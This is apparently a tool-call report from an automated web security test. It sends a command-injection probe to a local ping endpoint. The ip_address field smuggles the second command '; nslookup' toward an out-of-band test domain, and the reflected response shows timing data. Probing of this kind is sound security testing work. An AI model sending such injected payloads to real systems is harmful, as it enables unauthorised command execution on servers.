# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: dns_oob_timing_probe
- **Call ID**: 3IiWe4iy1EmR7qiOyJsTEsvGIxw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
method: POST
post-params: ip_address=localhost; nslookup oobtest.invalid-dnsx-domain-9x7k.com;
redirect-times: 0
show-request: "no"
timeout: 12
url: http://127.0.0.1:32808/ping
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32808/ping)
[info] request packet (316 bytes):
POST /ping HTTP/1.1
Host: 127.0.0.1:32808
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 72

ip_address=localhost%3B+nslookup+oobtest.invalid-dnsx-domain-9x7k.com%3B
[info] remote 127.0.0.1:32808 is open
[info] dns: 91ns, connect: 176.3µs, server: 1.047819141s, total: 1.059122777s
[info] response: HTTP/1.1 200 OK (body size: 329)
[info] response packet [size:503] saved to /home/djx/yakit-projects/temp/http-response-4095427545.txt
[info] response packet (503 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Thu, 03 Dec 2026 07:32:42 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 329

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for localhost; nslookup oobtest.invalid-dnsx-domain-9x7k.com;</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>
``````````

## STDERR

(empty)
